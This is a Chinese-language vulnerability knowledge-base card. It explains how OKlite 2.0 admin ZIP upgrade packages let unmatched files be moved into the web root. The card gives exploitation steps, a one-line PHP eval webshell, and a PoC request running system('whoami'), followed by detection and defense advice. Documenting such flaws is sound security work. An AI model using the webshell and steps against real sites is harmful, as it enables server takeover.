---
id: web-generic-file-upload-oklite-update-zip-unmatched-move-root-webshell
title: OKlite 2.0 后台在线升级：ZIP 更新包解压后 update_load 把未匹配文件移到站点根目录，包内 PHP 木马落 Web 根 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: oklite-update-zip-unmatched-move-root-webshell
tags:
- web
- php
- file-upload
- zip
- unzip
- webshell
- rce
- post-auth
- cms
- update-package
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
affected_versions: <= 2.0.0
verification:
  verified_by: verifier-V994
  verified_at: '2026-11-21T18:04:48+08:00'
  notes: 已对照原文核对：影响范围 OKlite <= 2.0.0 与卡内 affected_versions 一致；入口 update_control.php 的 zip_f/unzip_f、phpzip.php unzip 无校验解压、update_load 未匹配文件 mv 到 dir_root、shell.php 落根连接等与原文及 14 张图一致；后台需登录；dedup 与 phpok _cache 卡及 LyLme/ThinkPHP 等卡非同链；未实际复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-oklite-update-zip-unmatched-move-root-webshell/
draft: false
kb_aliases:
- OKlite 升级包 getshell
- 后台更新压缩包 getshell
- ZIP 离线包升级
- update_load 未匹配文件落根目录
- OKlite <= 2.0.0
---

## 一句话结论

OKlite（PHPOK 系 CMS）后台“在线升级 → ZIP 离线包升级”会把管理员上传的压缩包解压到 `data/update/`，随后 `update_load()` 遍历解压结果：`version.txt`、`delete.txt`、`run.php`、`*.sql` 与 `framework/` 前缀等特殊文件按升级逻辑处理，而**未匹配任何规则的普通文件被直接 `mv` 到站点根目录 `dir_root`**；攻击者上传内含 `shell.php` 的 zip，升级后木马即出现在 Web 根，访问/连接即可执行任意 PHP（需管理员会话）。

## 原理

- **入口**：`framework/admin/update_control.php::zip_f()` 构造“ZIP 离线包升级”上传表单（`framework/view/update_index.html` 中 `{url ctrl=update func=zip}`），提交后 `unzip_f()` 取 `zipfile` 附件 id，从附件表取出上传文件记录，调用 `$this->lib('phpzip')->unzip($rs['filename'],'data/update/')` 解压到 `data/update/`。
- **解压无校验**：`framework/libs/phpzip.php::unzip()` 优先 `ZipArchive::extractTo()`，否则用 `zip_open/zip_read` 逐条写出（`fopen(basename(entry),"w")`），全程不检查条目扩展名、路径或内容，压缩包内任何文件都会被释放。
- **升级器默认落根**：`update_load()` 用 `deep_ls(data/update)` 遍历文件：
  - `version.txt` 读版本、`delete.txt` 记录待删文件、`run.php` 跳过，`*.sql`（除 `table.sql`）作为 SQL 升级文件；
  - `framework/config/` 与 `framework/` 前缀的文件按升级规则迁移到程序目录；
  - 其余文件走最后分支 `if (is_file($value) && $tmp != 'table.sql') $this->lib('file')->mv($value, $this->dir_root.$tmp);`——**未识别的普通文件被移动到站点根目录**。
- **为什么成立**：升级包被当作可信输入，未匹配清单的文件默认动作是“复制到站点根”，没有扩展名白名单、签名或文件清单校验；`data/update/` 本身不可 Web 执行，但 `dir_root` 是 Web 根，PHP 文件移动后即可被解析。完整链：上传 zip → 解压到 data/update → update_load 将 shell.php 移到根目录 → 访问执行。

## 触发条件

- 目标为 OKlite <= 2.0.0（原文影响范围），且管理员后台“在线升级”功能可用。
- 已取得管理员会话（文章利用条件为“登陆后台”）。
- `data/update/` 与站点根目录可写；Web 服务器对根目录下的 `.php` 正常解析。
- 升级包上传处只限制扩展名/大小，不校验包内文件清单。

## 利用步骤

1. 制作 `shell.zip`，压缩包根放 `shell.php`，内容如 `<?php eval($_POST["cmd"]);?>`。
2. 登录后台，进入“在线升级 → ZIP 离线包升级”（页面提示需确保 `data/update` 可写）。
3. 选择该 zip 上传，点击“开始升级”；服务端解压到 `data/update/` 并执行 `update_load()`。
4. 页面返回“升级成功”，未匹配的 `shell.php` 被移动到站点根目录。
5. 访问 `http://target/shell.php`，用菜刀/蚁剑以 `cmd` 参数连接，执行命令即 getshell。

## PoC

```text
# shell.zip 内容:
#   shell.php
#   <?php eval($_POST["cmd"]);?>

# 后台操作：
#   在线升级 -> 压缩包升级 -> 选择 shell.zip -> 开始升级
#   页面提示：升级成功

# 验证：
POST /shell.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

cmd=system('whoami');
```

## 变体与关联

- 变体：同一 `update_load()` 逻辑下，`framework/` 前缀文件会被迁移到程序目录，也可用于覆盖程序文件；`delete.txt` 可配合删除文件。
- 变体：主题/插件/语言包等后台 zip 导入点若也“解压后按清单迁移”，可复用同一思路。
- 关联：[[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]]（主题 zip 直接解压到 Web 目录）、[[web-generic-file-upload-lylme-update-zip-extract-rce]]（更新接口解压到站点根）、[[web-generic-file-upload-import-extract-before-validate-cache-webshell]]（phpok 模块导入失败残留 `_cache`，同产品系不同版本/不同失败路径）、[[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]（上传+任意解压两端点组合）。
- 差异：本条不是直接 `extractTo(webroot)`，而是先解压到不可执行的 `data/update/`，再由升级器把“清单之外”的文件默认迁移到站点根，属于升级包白名单逻辑的默认落根缺陷。

## 检测与防御

- 升级包必须签名校验并核对文件清单（白名单），清单外文件一律拒绝而非默认落根。
- 解压目录与 Web 根隔离，升级文件由后台进程按清单逐项安装，禁止包内 PHP 等可执行文件进入 Web 目录。
- 后台强口令 + 二次认证，升级功能仅限可信管理员并记录操作审计。
- 检测：`data/update/` 解压后出现向站点根迁移的 `.php` 文件；升级操作后根目录新增/修改脚本文件；同一管理员短时间上传升级包并访问根目录新文件。
